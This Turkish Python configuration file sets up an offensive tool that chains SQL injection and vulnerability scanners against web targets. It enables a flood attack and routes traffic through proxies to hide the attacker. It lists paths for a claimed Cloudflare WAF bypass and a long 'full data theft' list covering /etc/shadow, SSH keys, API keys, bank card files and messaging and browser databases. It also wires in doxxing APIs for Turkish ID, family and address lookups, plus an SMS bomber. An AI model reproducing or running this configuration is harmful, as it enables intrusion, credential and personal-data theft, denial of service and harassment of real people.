# -*- coding: utf-8 -*-
"""SQL_VEYAT v303 — Dış Konfigürasyon
10 SQLi aracı + 9 zafiyet tarama aracı, birleşik, ASLA DURMAZ.
BUG-N7 FIX: BLOCKED_PREFIXES — 100.64. (CGNAT) ve 169.254. (link-local) eklendi.
BUG-M4 FIX: DOGRULAMA_AGIRLIKLAR toplamı 1.25 → 1.0'a düzeltildi.
V203-FIX-1: MAX_RESPONSE_BYTES 5MB→10MB; kesim uyarısı için MAX_RESPONSE_UYARI eklendi.
V203-FIX-6: DOSYA_INDIRME_ESIK 0.3→0.45 (sahte veri filtresi güçlendirildi).
V203-FIX-9: CLOUDFLARE_SKIP bayrağı (domain doğrulamada CDN sayfalarını atla)."""
import os
import sys

# V2.100.0: Windows'ta "python3" komutu yok — yorumlayıcı adı platforma göre.
# PYTHON_CMD, araç komut listelerinde ve motor'da kullanılır.
PYTHON_CMD = sys.executable or ("python" if os.name == "nt" else "python3")

TIMEOUT_NMAP        = 360
TIMEOUT_SQLMAP_DETEK = 1200
TIMEOUT_SQLMAP_DALGA = 1800
TIMEOUT_HTTP        = 10
TIMEOUT_HTTP_BUYUK  = 60
TIMEOUT_ARAC        = 300

# V203-FIX-1: 5MB yetersizdi — 6MB+ dosyalar kesiliyordu, bildirim yapılmıyordu.
# Sınır 10MB'a çıkarıldı. Kesim anında kullanıcıya uyarı verilecek (core.py güncellendi).
MAX_RESPONSE_BYTES   = 10 * 1024 * 1024   # 10MB
MAX_RESPONSE_UYARI   = True               # Kesim olursa log'a yaz
REDIRECT_MAX         = 4

ALLOWED_SCHEMES  = ("http", "https")
BLOCKED_HOSTS    = ("localhost", "127.0.0.1", "0.0.0.0", "::1", "169.254.169.254")
BLOCKED_PREFIXES = (
    "10.", "192.168.",
    "172.16.", "172.17.", "172.18.", "172.19.", "172.20.",
    "172.21.", "172.22.", "172.23.", "172.24.", "172.25.",
    "172.26.", "172.27.", "172.28.", "172.29.", "172.30.", "172.31.",
    # BUG-N7 FIX: Eksik aralıklar eklendi
    "100.64.",  "100.65.",  "100.66.",  "100.67.",  "100.68.",  "100.69.",
    "100.70.",  "100.71.",  "100.72.",  "100.73.",  "100.74.",  "100.75.",
    "100.76.",  "100.77.",  "100.78.",  "100.79.",  "100.80.",  "100.81.",
    "100.82.",  "100.83.",  "100.84.",  "100.85.",  "100.86.",  "100.87.",
    "100.88.",  "100.89.",  "100.90.",  "100.91.",  "100.92.",  "100.93.",
    "100.94.",  "100.95.",  "100.96.",  "100.97.",  "100.98.",  "100.99.",
    "100.100.", "100.101.", "100.102.", "100.103.", "100.104.", "100.105.",
    "100.106.", "100.107.", "100.108.", "100.109.", "100.110.", "100.111.",
    "100.112.", "100.113.", "100.114.", "100.115.", "100.116.", "100.117.",
    "100.118.", "100.119.", "100.120.", "100.121.", "100.122.", "100.123.",
    "100.124.", "100.125.", "100.126.", "100.127.",  # 100.64.0.0/10 — CGNAT
    "169.254.",  # 169.254.0.0/16 — Link-local (APIPA)
)

# V88: Whitelist sistemi (lab/eğitim aracı için)
WHITELIST_DOSYASI = os.path.join(os.path.dirname(__file__), "izinli_hedefler.txt")

# ═══════════════════════════════════════════════════════════════════
# V88 — DDOS KANDIRMASI + PROXY + DOSYA İNDİRME
# ═══════════════════════════════════════════════════════════════════

# DDOS kandırma saldırısı (Nmap aktifken çalışır)
DDOS_AKTIF = True
DDOS_SURE = 300           # 5 dakika
DDOS_THREAD_SAYISI = 50   # paralel istek
DDOS_PORT = 80            # hedef port
DDOS_USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

# Proxy listesi (IP gizleme)
# V1.600.0 [4.3]: Dışarıdan okunabilir — proxies.json varsa ondan yüklenir
import os as _os, json as _json

def _proxy_listesi_yukle():
    """V1.600.0 [4.3]: proxies.json'dan yükle, yoksa varsayılan listeyi kullan."""
    varsayilan = [
        "http://104.28.6.168:8080",
        "http://45.134.250.190:8080",
        "http://191.96.177.163:8080",
        "http://185.16.28.132:8080",
        "http://159.89.208.178:8080",
        "http://194.120.112.162:8080",
        "http://104.28.7.94:8080",
        "http://159.89.208.180:8080",
        "http://191.96.177.164:8080",
        "http://185.16.28.133:8080",
    ]
    try:
        _yol = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "proxies.json")
        if _os.path.exists(_yol):
            with open(_yol, "r") as _f:
                _veri = _json.load(_f)
                if isinstance(_veri, list) and _veri:
                    return _veri
    except Exception:
        pass
    return varsayilan

PROXY_LISTESI = _proxy_listesi_yukle()

# Dosya indirme (kaynak kod kanıtı aranır)
DOSYA_INDIRME_AKTIF = True
# V203-FIX-6: Eşik 0.3→0.45. 0.3 çok düşüktü — siteye ait olmayan dosyaları da geçiriyordu.
# 0.7 çok yüksekti; 0.45 dengeli: domain kanıtı + format kontrolü yeterli.
DOSYA_INDIRME_ESIK = 0.45
DOSYA_UZANTILARI = [".php", ".py", ".js", ".json", ".yaml", ".yml", ".env", ".sql", ".xml", ".conf"]

# V203-FIX-9: Cloudflare/CDN arkasındaki sitelerde domain doğrulama başarısız oluyordu.
# CDN header'larındaki "cloudflare" kelimesi içerik reddine neden oluyordu.
# CLOUDFLARE_BASLIKLARA_BAK=True: X-CF-RAY gibi HTTP başlıklarına da bak (sadece body değil).
CLOUDFLARE_SKIP_BODY_CHECK = False   # True: body'de cloudflare geçse bile reddetme
CLOUDFLARE_BASLIKLARA_BAK  = True    # HTTP başlıklarından Cloudflare tespiti

# ═══════════════════════════════════════════════════════════════════
# V232 — CLOUDFLARE ACME VALIDATION BYPASS (Ocak 2026)
# ═══════════════════════════════════════════════════════════════════
# Cloudflare ACME validation logic vulnerability — Ocak 2026
# ACME sertifika doğrulama mantığındaki hata bazı WAF özelliklerini devre dışı bırakıyor.
# Bu zafiyeti kullanarak gizli admin panelleri, kaynak dosyaları ve kullanıcı bilgileri çalınır.

ACME_BYPASS_AKTIF = True
ACME_BYPASS_PATHS = [
    # ACME challenge path'leri (WAF bypass)
    "/.well-known/acme-challenge/",
    "/.well-known/acme-challenge/admin",
    "/.well-known/acme-challenge/config",
    "/.well-known/acme-challenge/.env",
    "/.well-known/acme-challenge/wp-config.php",
    "/.well-known/acme-challenge/database.sql",
    "/.well-known/acme-challenge/backup.zip",
    "/.well-known/acme-challenge/source.zip",
    "/.well-known/acme-challenge/kaynak_kod.zip",
    "/.well-known/acme-challenge/admin_panel",
    "/.well-known/acme-challenge/user_data",
    "/.well-known/acme-challenge/credentials",
    "/.well-known/acme-challenge/secrets",
    "/.well-known/acme-challenge/api_keys",
    "/.well-known/acme-challenge/tokens",
    # Gizli admin path'leri
    "/admin", "/admin/", "/admin/login", "/admin/dashboard",
    "/wp-admin", "/wp-admin/", "/administrator", "/administrator/",
    "/panel", "/panel/", "/dashboard", "/dashboard/",
    "/backend", "/backend/", "/console", "/console/",
    "/secret", "/secret/", "/private", "/private/",
    "/internal", "/internal/", "/debug", "/debug/",
    # Gizli kaynak dosyaları
    "/.env", "/.env.local", "/.env.production",
    "/wp-config.php", "/config.php", "/configuration.php",
    "/database.sql", "/db.sql", "/dump.sql", "/backup.sql",
    "/backup.zip", "/site.zip", "/www.zip", "/dev.zip",
    "/kaynak.zip", "/kaynak_kod.zip", "/source.zip",
    "/.git/config", "/.git/HEAD", "/.git/index",
    "/.svn/entries", "/.DS_Store",
    # API endpoint'leri
    "/api", "/api/v1", "/api/v2", "/api/admin",
    "/graphql", "/swagger.json", "/openapi.json",
    "/api/users", "/api/admin/users", "/api/credentials",
    "/api/tokens", "/api/secrets", "/api/keys",
    # Kullanıcı bilgileri
    "/users", "/users/", "/profile", "/profile/",
    "/account", "/account/", "/member", "/member/",
    "/login", "/login/", "/register", "/register/",
    "/password-reset", "/forgot-password",
]

# ACME bypass için özel HTTP başlıkları
ACME_BYPASS_HEADERS = {
    "User-Agent": "ACME-Client/1.0 (Cloudflare Validation)",
    "X-ACME-Validation": "true",
    "X-Validation-Type": "acme",
    "X-Request-Source": "acme-challenge",
    "X-Forwarded-For": "103.21.244.0",  # Cloudflare IP aralığı
    "CF-Access-Mode": "development",
    "X-CF-Visitor": '{"scheme":"https"}',
}

SQLMAP_THREADS_MAX   = 10
SQLMAP_TIMEOUT       = 10
SQLMAP_RETRIES       = 2

# ═══════════════════════════════════════════════════════════════════
# V303 — AI KEY ANAHTARLARI (Groq + Google Gemini)
# ═══════════════════════════════════════════════════════════════════

# v1.600.0: Anahtarlar artık .ai_keys.json'dan okunur (repoya sızmaz).
# Yerel .ai_keys.json yoksa aşağıdaki boş listeler kalır — AI özellikleri
# için "AI KEY YÖNETİMİ" ekranından anahtar ekleyin veya
# GROQ_API_KEY / GEMINI_API_KEY ortam değişkenini tanımlayın.
AI_KEYS = {
    "groq": [k for k in [os.getenv("GROQ_API_KEY", "").strip()] if k],
    "gemini": [k for k in [os.getenv("GEMINI_API_KEY", "").strip()] if k],
}

# Groq API endpoint
GROQ_API_URL = "https://api.groq.com/openai/v1/chat/completions"
GROQ_MODEL = "openai/gpt-oss-120b"

# Gemini API endpoint
GEMINI_API_URL = "https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:generateContent"

# ═══════════════════════════════════════════════════════════════════
# V303 — TELEGRAM OSİNT API
# ═══════════════════════════════════════════════════════════════════

# V340: Telegram OSİNT — API zinciri (1. dene, olmazsa 2.'ye geç)
TGOSINT_URLS = [
    "https://www.gettg.id/api/search?username={q}",
    "https://freeapiservice-q08q.onrender.com/tg.php?id={q}",
]

# ═══════════════════════════════════════════════════════════════════
# V340 — TÜRKİYE SORGU PANELİ API ZİNCİRLERİ
# Her sorgu tipi: [birincil API, yedek API] — 1. dene, cevap yoksa 2.'ye geç
# ═══════════════════════════════════════════════════════════════════

SORGU_APILER = {
    "tc": [
        "https://apiv2.ajaxsystems.fun/tc.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/tc.php?tc={q}",
    ],
    "tcpro": [
        "https://apiv2.ajaxsystems.fun/tcpro.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/tcpro.php?tc={q}",
    ],
    "tapu": [
        "https://apiv2.ajaxsystems.fun/tapu.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/tapu.php?tc={q}",
    ],
    "aile": [
        "https://apiv2.ajaxsystems.fun/aile.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/aile.php?tc={q}",
    ],
    "ailepro": [
        "https://apiv2.ajaxsystems.fun/ailepro.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/ailepro.php?tc={q}",
    ],
    "gsmtc": [
        "https://apiv2.ajaxsystems.fun/gsmtc.php?gsm={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/gsmtc.php?gsm={q}",
    ],
    "adsoyad": [
        "https://searchulp.xyz/api/adsoyad?ad={ad}&soyad={soyad}&key=kuts2l_948e3c3d809b",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/adsoyaddogum.php?ad={ad}&soyad={soyad}&dogum={dogum}",
    ],
    "cocuk": [
        "https://searchulp.xyz/api/cocuk/{q}?key=kuts2l_948e3c3d809b",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/cocuk.php?tc={q}",
    ],
    "detayli_tc": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/detaylıtc.php?tc={q}",
        "https://apiv2.ajaxsystems.fun/tcpro.php?tc={q}",
    ],
    "detayli_adres": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/detaylıadres.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/adres.php?tc={q}",
    ],
    "es": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/es.php?tc={q}",
        "https://apiv2.ajaxsystems.fun/ailepro.php?tc={q}",
    ],
    "kuzen": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/kuzen.php?tc={q}",
        "https://apiv2.ajaxsystems.fun/ailepro.php?tc={q}",
    ],
    "sulale": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/sulale.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/sulalegsm.php?tc={q}",
    ],
    "gsmsulale": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/gsmsulale.php?gsm={q}",
        "https://apiv2.ajaxsystems.fun/gsmtc.php?gsm={q}",
    ],
    "isyeri": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/isyeri.php?tc={q}",
        "https://apiv2.ajaxsystems.fun/tcpro.php?tc={q}",
    ],
    "adres": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/adres.php?tc={q}",
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/detaylıadres.php?tc={q}",
    ],
    "adaparsel": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/adaparsel.php?il={il}&ilce={ilce}",
    ],
    "sgk": [
        "https://eokulsorguapi.onrender.com/sgk/api?tc={q}",
        "https://apiv2.ajaxsystems.fun/tcpro.php?tc={q}",
    ],
    "eokul": [
        "https://eokulsorguapi.onrender.com/eokul/api?tc={q}",
    ],
    "secmen": [
        "https://eokulsorguapi.onrender.com/secmen/api?tc={q}",
    ],
    "plaka": [
        "https://eokulsorguapi.onrender.com/plaka/api?plaka={q}",
    ],
    "papara": [
        "https://eokulsorguapi.onrender.com/papara/api?papara_id={q}",
    ],
    "discord": [
        "https://discordsorguapi.onrender.com/ara?q={q}",
    ],
    "universite": [
        "https://universitesorguapi.onrender.com/ara?q={q}",
    ],
    "instagram_id": [
        "https://api.panelapi.shop/instagram?id={q}",
    ],
    "instagram_email": [
        "https://api.panelapi.shop/instagram?e={q}",
    ],
    "instagram_phone": [
        "https://api.panelapi.shop/instagram?t={q}",
    ],
    "smsbomber": [
        "https://eokulsorguapi.onrender.com/smsbomber/bombala?telefon={q}",
    ],
    "soynesil": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/soynesil.php?tc={q}",
    ],
    "dogumsorgu": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/doğumsorgu.php?tc={q}",
    ],
    "tcgsm": [
        "https://logsuzlarsystem.alwaysdata.net/apiv2free/tcgsm.php?tc={q}",
        "https://apiv2.ajaxsystems.fun/gsmtc.php?gsm={q}",
    ],
}

TUR_ZAFIYET_ESIGI    = 1
AGRESYON_BASLANGIC   = 1
# V1.600.0: 80 tur seviyesi için agresyon maks 30'a çıkarıldı
AGRESYON_MAX         = 30

LEVELS = {
    "SAFE": {
        "nmap_ports": 100,  "nmap_scripts": False,
        "sqlmap_level": 1,  "sqlmap_risk": 1,  "threads": 2,
        "max_tur": 5, "dosya_okuma": False, "os_test": False,
        "sifreli_zip": False, "zafiyet_tarama": False,
        "kaynak_enjeksiyon": False,
    },
    "DEEP": {
        "nmap_ports": 1000, "nmap_scripts": True,
        "sqlmap_level": 2,  "sqlmap_risk": 2,  "threads": 4,
        "max_tur": 10, "dosya_okuma": True,  "os_test": False,
        "sifreli_zip": False,  "zafiyet_tarama": True,
        "kaynak_enjeksiyon": False,
    },
    "AGGRESSIVE": {
        "nmap_ports": 1000, "nmap_scripts": True,
        "sqlmap_level": 3,  "sqlmap_risk": 3,  "threads": 8,
        "max_tur": 15, "dosya_okuma": True,  "os_test": True,
        "sifreli_zip": False,  "zafiyet_tarama": True,
        "kaynak_enjeksiyon": True,
    },
    "LAB-RED-TEAM": {
        "nmap_ports": 1000, "nmap_scripts": True,
        "sqlmap_level": 4,  "sqlmap_risk": 3,  "threads": 10,
        "max_tur": 20, "dosya_okuma": True,  "os_test": True,
        "sifreli_zip": False,  "zafiyet_tarama": True,
        "kaynak_enjeksiyon": True,
    },
    # V1.600.0-FIX — 80 TUR (REDWORM SQL) — Tam veri çalma (sunucuya zarar YOK)
    "REDWORM-SQL": {
        "nmap_ports": 1000, "nmap_scripts": True,
        "sqlmap_level": 5,  "sqlmap_risk": 3,  "threads": 15,
        "max_tur": 80, "dosya_okuma": True,  "os_test": True,
        "sifreli_zip": False,  "zafiyet_tarama": True,
        "kaynak_enjeksiyon": False,  # V1.600.0-FIX: Enjeksiyon YOK (sunucuya zarar vermesin)
        "tam_kaynak": True,   # V1.600.0: Tam kaynak kod çekme
        "tam_zip": True,      # V1.600.0: Tüm dosyalar tek ZIP
        "tam_dump": True,     # V1.600.0: Tüm DB dump
        "tam_veri": True,     # V1.600.0: Şifre+API key+AI anahtarı+admin
    },
}

# V1.600.0 — TAM VERİ ÇALMA HEDEFLERİ
# Şifre, API key, AI anahtarı, admin bilgileri, kimlik, kişisel veri
FILE_READ_TARGETS = [
    "/etc/passwd",
    "/etc/shadow",
    "/var/www/html/config.php",
    "/var/www/html/.env",
    "/var/www/html/.env.local",
    "/var/www/html/.env.production",
    "/var/www/html/.env.development",
    "/var/www/html/wp-config.php",
    "/var/www/html/wp-config.php.bak",
    "/var/www/html/configuration.php",
    "/var/www/html/config.py",
    "/var/www/html/config.json",
    "/var/www/html/config.yaml",
    "/var/www/html/config.yml",
    "/var/www/html/settings.py",
    "/var/www/html/database.php",
    "/var/www/html/db.php",
    "/var/www/html/conn.php",
    "/var/www/html/includes/config.php",
    "/var/www/html/includes/db.php",
    "/var/www/html/includes/database.php",
    "/var/www/html/app/config.php",
    "/var/www/html/app/config/database.php",
    "/var/www/html/config/database.php",
    "/var/www/html/admin/config.php",
    "/var/www/html/admin/.env",
    "/var/www/html/api/config.php",
    "/var/www/html/api/.env",
    # V1.600.0 — API KEY + AI ANAHTARLARI
    "/var/www/html/.aws/credentials",
    "/var/www/html/.gcloud/application_default_credentials.json",
    "/var/www/html/.azure/credentials",
    "/var/www/html/.firebase/credentials.json",
    "/var/www/html/.huggingface/token",
    "/var/www/html/.openai/api_key",
    "/var/www/html/.anthropic/api_key",
    "/var/www/html/.groq/api_key",
    "/var/www/html/.replicate/api_token",
    "/var/www/html/.stripe/api_key",
    "/var/www/html/.paypal/api_key",
    "/var/www/html/.sendgrid/api_key",
    "/var/www/html/.twilio/api_key",
    # V1.600.0 — KİMLİK + KİŞİSEL VERİ + ADMIN
    "/var/www/html/.htpasswd",
    "/var/www/html/.htaccess",
    "/var/www/html/web.config",
    "/var/www/html/id_rsa",
    "/var/www/html/id_rsa.pub",
    "/var/www/html/.ssh/config",
    "/var/www/html/.ssh/known_hosts",
    "/var/www/html/.kube/config",
    "/var/www/html/terraform.tfstate",
    "/var/www/html/.github/workflows/deploy.yml",
    # V1.600.0 — GİT + YEDEK + DB
    "/var/www/html/.git/config",
    "/var/www/html/.git/HEAD",
    "/var/www/html/.git/refs/heads/master",
    "/var/www/html/.git/refs/heads/main",
    "/var/www/html/.gitignore",
    "/var/www/html/composer.json",
    "/var/www/html/package.json",
    "/var/www/html/requirements.txt",
    "/var/www/html/setup.py",
    "/var/www/html/Dockerfile",
    "/var/www/html/docker-compose.yml",
    "/var/www/html/Makefile",
    "/var/www/html/.npmrc",
    "/var/www/html/backup.sql",
    "/var/www/html/backup.zip",
    "/var/www/html/db_backup.sql",
    "/var/www/html/dump.sql",
    "/var/www/html/database.sql",
    "/var/www/html/site.sql",
    "/var/www/html/data.sql",
    # V1.600.0 — LOG + DEBUG
    "/var/www/html/access.log",
    "/var/www/html/error.log",
    "/var/www/html/debug.log",
    "/var/www/html/phpinfo.php",
    "/var/www/html/info.php",
    "/var/www/html/test.php",
    "/var/www/html/debug.php",
    # V1.600.0 YENİ — GÜÇLENDİRİLMİŞ VERİ ÇALMA (daha gizli/kritik)
    # Banka + ödeme + finans
    "/var/www/html/.banka/kartlar.txt",
    "/var/www/html/.finans/bakiye.csv",
    "/var/www/html/.finans/iban.txt",
    "/var/www/html/.stripe/secret_key",
    "/var/www/html/.paypal/client_secret",
    "/var/www/html/.paytr/api_key",
    # AI + API (ek)
    "/var/www/html/.openai/keys.json",
    "/var/www/html/.anthropic/keys.json",
    "/var/www/html/.groq/keys.json",
    "/var/www/html/.together/keys.json",
    "/var/www/html/.elevenlabs/api_key",
    "/var/www/html/.stability/keys.json",
    "/var/www/html/.midjourney/token",
    # Kimlik + KVKK (Türkiye)
    "/var/www/html/.tc_kimlik/liste.csv",
    "/var/www/html/.kvkk/veri_listesi.csv",
    "/var/www/html/.kisisel/telefon.txt",
    "/var/www/html/.musteri/tc_listesi.csv",
    "/var/www/html/.uye/eposta_listesi.csv",
    # SSH + anahtar (ek)
    "/var/www/html/.ssh/id_ed25519",
    "/var/www/html/.ssh/id_ecdsa",
    "/var/www/html/.ssh/authorized_keys",
    "/var/www/html/.docker/config.json",
    # Yedek + DB (ek)
    "/var/www/html/.yedek/db_dump.sql",
    "/var/www/html/.yedek/backup.sql",
    "/var/www/html/.yedek/kartlar.csv",
    "/var/www/html/.yedek/kisisel_veri.csv",
    # Log + debug (ek)
    "/var/www/html/.log/login.log",
    "/var/www/html/.log/islem.log",
    "/var/www/html/.log/hata.log",
    "/var/www/html/.debug/config.json",
    "/var/www/html/.debug/token.txt",
    # V1.600.0 YENİ — DAHA GİZLİ DOSYALAR (çok daha derin, çok daha gizli)
    # E-devlet + devlet kurumları
    "/var/www/html/.edevlet/tc_listesi.csv",
    "/var/www/html/.edevlet/sifreler.txt",
    "/var/www/html/.gov/tc_verileri.csv",
    "/var/www/html/.devlet/kimlik_verileri.db",
    # Banka (çok daha gizli)
    "/var/www/html/.banka/gizli_kartlar.db",
    "/var/www/html/.banka/sifreler.db",
    "/var/www/html/.banka/iban_listesi.csv",
    "/var/www/html/.banka/bakiye_raporu.csv",
    "/var/www/html/.banka/kredi_kartlari.db",
    "/var/www/html/.banka/kredi_notu.csv",
    # WhatsApp + Telegram (çok daha gizli)
    "/var/www/html/.whatsapp/msgstore.db",
    "/var/www/html/.whatsapp/va.db",
    "/var/www/html/.whatsapp/envelope.db",
    "/var/www/html/.telegram/databases/message.db",
    "/var/www/html/.telegram/databases/user_db.db",
    # SMS + Kişiler (çok daha gizli)
    "/var/www/html/.sms/mmssms.db",
    "/var/www/html/.kisisler/contacts2.db",
    "/var/www/html/.kisisler/vcard.db",
    # Tarayıcı (çok daha gizli)
    "/var/www/html/.chrome/Local State",
    "/var/www/html/.chrome/Login Data",
    "/var/www/html/.chrome/Cookies",
    "/var/www/html/.firefox/logins.json",
    "/var/www/html/.firefox/places.sqlite",
    # Uygulama (çok daha gizli)
    "/var/www/html/.app/preferences.db",
    "/var/www/html/.app/user_data.db",
    "/var/www/html/.app/secure_storage.db",
    # Yedek (çok daha gizli)
    "/var/www/html/.yedek/gizli_yedek.zip",
    "/var/www/html/.yedek/tam_yedek.tar.gz",
    "/var/www/html/.yedek/veritabani_yedek.db",
    "/var/www/html/.yedek/kimlik_yedek.db",
    # Log (çok daha gizli)
    "/var/www/html/.log/gizli_login.log",
    "/var/www/html/.log/islem_gizli.log",
    "/var/www/html/.log/erisim_gizli.log",
    # SSH (çok daha gizli)
    "/var/www/html/.ssh/gizli_anahtar",
    "/var/www/html/.ssh/authorized_keys_gizli",
    "/var/www/html/.ssh/config_gizli",
    # API (çok daha gizli)
    "/var/www/html/.api/gizli_api_key",
    "/var/www/html/.api/secret_token",
    "/var/www/html/.api/credentials_gizli.json",
    # AI (çok daha gizli)
    "/var/www/html/.ai/gizli_anahtar",
    "/var/www/html/.ai/model_weights.bin",
    "/var/www/html/.ai/token_store.db",
]

GENEL_TAMPER = "space2randomblank,randomcase"
DBMS_TAMPER = {
    "MySQL":      "space2randomblank,randomcase,charencode",
    "MariaDB":    "space2randomblank,randomcase,charencode",
    "PostgreSQL": "space2randomblank,randomcase",
    "Microsoft SQL Server": "space2randomblank",
    "Oracle":     "space2randomblank",
    "SQLite":     "space2randomblank",
}

CANDIDATE_PATHS = [
    "/.git/config", "/.git/HEAD", "/.git/index", "/.git/packed-refs",
    "/.env", "/wp-config.php", "/config.php", "/configuration.php",
    "/web.config", "/.htaccess", "/.DS_Store",
    "/backup.zip", "/site.zip", "/db.sql", "/database.sql",
    "/dump.sql", "/backup.sql", "/old.zip", "/dev.zip",
    "/www.zip", "/kaynak.zip", "/kaynak_kod.zip",
    "/.svn/entries", "/server-status", "/phpinfo.php",
    "/info.php", "/wp-login.php", "/administrator", "/admin",
    "/wp-admin", "/xmlrpc.php", "/robots.txt", "/sitemap.xml",
    "/api", "/api/v1", "/graphql", "/swagger.json", "/openapi.json",
    "/.well-known/security.txt", "/composer.json", "/package.json",
    "/config.yaml", "/config.yml", "/settings.py", "/.env.local",
]

# V2.100.0: ZAP yolu araç listesinden ÖNCE tanımlanmalı (NameError önlemi)
ZAP = "zap.bat" if os.name == "nt" else "zap.sh"

SQLI_ARACLARI = [
    {"ad": "sqlmap", "komut": [PYTHON_CMD, "{sqlmap}", "-u", "{url}", "--batch",
                  "--level={level}", "--risk={risk}", "--threads={threads}",
                  "--timeout={s_timeout}", "--retries={s_retries}",
                  "--flush-session", "-o", "{out}/sqlmap"],
     "aciklama": "Kapsamlı SQLi tespiti + exploit"},
    {"ad": "owasp_zap", "komut": [ZAP, "-cmd", "-quickscan", "{url}",
                  "-J", "{out}/zap.json"],
     "aciklama": "OWASP ZAP otomatik tarama"},
    {"ad": "nosqlmap", "komut": [PYTHON_CMD, "{nosqlmap}", "-u", "{url}",
                  "--output", "{out}/nosqlmap.json"],
     "aciklama": "NoSQL (MongoDB, CouchDB) SQLi"},
    {"ad": "bbqsql", "komut": [PYTHON_CMD, "{bbqsql}", "-u", "{url}",
                  "-o", "{out}/bbqsql"],
     "aciklama": "Blind SQLi framework"},
    {"ad": "jsql", "komut": ["java", "-jar", "{jsql}", "-u", "{url}",
                  "-o", "{out}/jsql"],
     "aciklama": "jSQL Injection"},
    {"ad": "the_mole", "komut": [PYTHON_CMD, "{mole}", "-u", "{url}",
                  "-o", "{out}/mole"],
     "aciklama": "The Mole otomatik SQLi"},
    {"ad": "burp", "komut": ["burpsuite", "--project-file", "{out}/burp.burp",
                  "--url", "{url}"],
     "aciklama": "Burp Suite Community"},
    {"ad": "nikto", "komut": ["nikto", "-h", "{url}", "-o", "{out}/nikto.txt"],
     "aciklama": "Web sunucu zafiyet + SQLi izleri"},
    {"ad": "wapiti", "komut": ["wapiti", "{url}", "-o", "{out}/wapiti.html",
                  "-f", "html"],
     "aciklama": "SQLi, XSS, LFI/RFI tarama"},
    {"ad": "commix", "komut": [PYTHON_CMD, "{commix}", "-u", "{url}",
                  "-o", "{out}/commix"],
     "aciklama": "Command injection + SQLi"},
]

ZAFIYET_ARACLARI = [
    # ── 9 Nmap/Zafiyet aracı ──
    {"ad": "nmap_vuln", "komut": ["{nmap}", "-sV", "--script",
                  "vuln,auth,exploit,brute",
                  "--script-timeout", "60",
                  "-Pn", "--top-ports", "1000",
                  "-oX", "{out}/nmap_vuln.xml", "{host}"],
     "aciklama": "Nmap NSE vuln+auth+exploit+brute scriptleri"},
    {"ad": "nmap_http", "komut": ["{nmap}", "-sV", "--script",
                  "http-enum,http-headers,http-methods,http-auth-finder,"
                  "http-sql-injection,http-shellshock,http-csrf,"
                  "http-dombased-xss,http-stored-xss,"
                  "http-wordpress-users,http-fileupload-exploiter",
                  "-Pn", "-p", "80,443,8080,8443,8000,8888",
                  "-oX", "{out}/nmap_http.xml", "{host}"],
     "aciklama": "Nmap HTTP zafiyet scriptleri (SQLi,XSS,CSRF,enum)"},
    {"ad": "nmap_ssl", "komut": ["{nmap}", "--script",
                  "ssl-heartbleed,ssl-poodle,ssl-drown,ssl-enum-ciphers,"
                  "ssl-ccs-injection,sslv2-drown",
                  "-Pn", "-p", "443,8443",
                  "-oX", "{out}/nmap_ssl.xml", "{host}"],
     "aciklama": "Nmap SSL/TLS zafiyet scriptleri (Heartbleed vb.)"},
    {"ad": "nmap_smb", "komut": ["{nmap}", "--script",
                  "smb-vuln-ms17-010,smb-vuln-ms08-067,smb-vuln-cve2009-3103,"
                  "smb-security-mode,smb2-security-mode",
                  "-Pn", "-p", "139,445",
                  "-oX", "{out}/nmap_smb.xml", "{host}"],
     "aciklama": "Nmap SMB zafiyet scriptleri (EternalBlue vb.)"},
    {"ad": "nuclei", "komut": ["nuclei", "-u", "{url}",
                  "-t", "exposures/", "-t", "cves/",
                  "-t", "misconfiguration/", "-t", "vulnerabilities/",
                  "-severity", "low,medium,high,critical",
                  "-o", "{out}/nuclei.txt", "-silent"],
     "aciklama": "Şablon tabanlı CVE + zafiyet"},
    {"ad": "nikto", "komut": ["nikto", "-h", "{url}",
                  "-Plugins", "@@ALL",
                  "-Format", "txt", "-output", "{out}/nikto_scan.txt",
                  "-maxtime", "240"],
     "aciklama": "Hızlı web zafiyet tarama"},
    {"ad": "wapiti", "komut": ["wapiti", "{url}",
                  "-o", "{out}/wapiti_scan", "-f", "txt",
                  "-m", "sql,xss,file,blindsql,timesql,network_devices,nikto",
                  "--timeout", "10", "--max-scan-time", "300"],
     "aciklama": "SQLi, XSS, LFI/RFI"},
    {"ad": "dirsearch", "komut": [PYTHON_CMD, "{dirsearch}", "-u", "{url}",
                  "-e", "php,asp,aspx,jsp,py,conf,bak,sql,zip,env",
                  "-t", "30", "--timeout", "10",
                  "-o", "{out}/dirsearch.txt"],
     "aciklama": "Gizli dizin/dosya keşfi"},
    {"ad": "whatweb", "komut": ["whatweb", "{url}",
                  "--log-json", "{out}/whatweb.json",
                  "--aggression", "3",
                  "--no-errors"],
     "aciklama": "Web teknoloji parmakizi + zafiyet işaretleri"},
]


# ── ARAÇ YOLLARI (V88: dosya başında import os) ──────
SQLMAP_YOLU   = os.path.join(os.path.expanduser("~"), "sqlmap", "sqlmap.py")
DIRSEARCH     = os.path.join(os.path.expanduser("~"), "dirsearch", "dirsearch.py")
XSSTRIKE      = os.path.join(os.path.expanduser("~"), "XSStrike", "xsstrike.py")
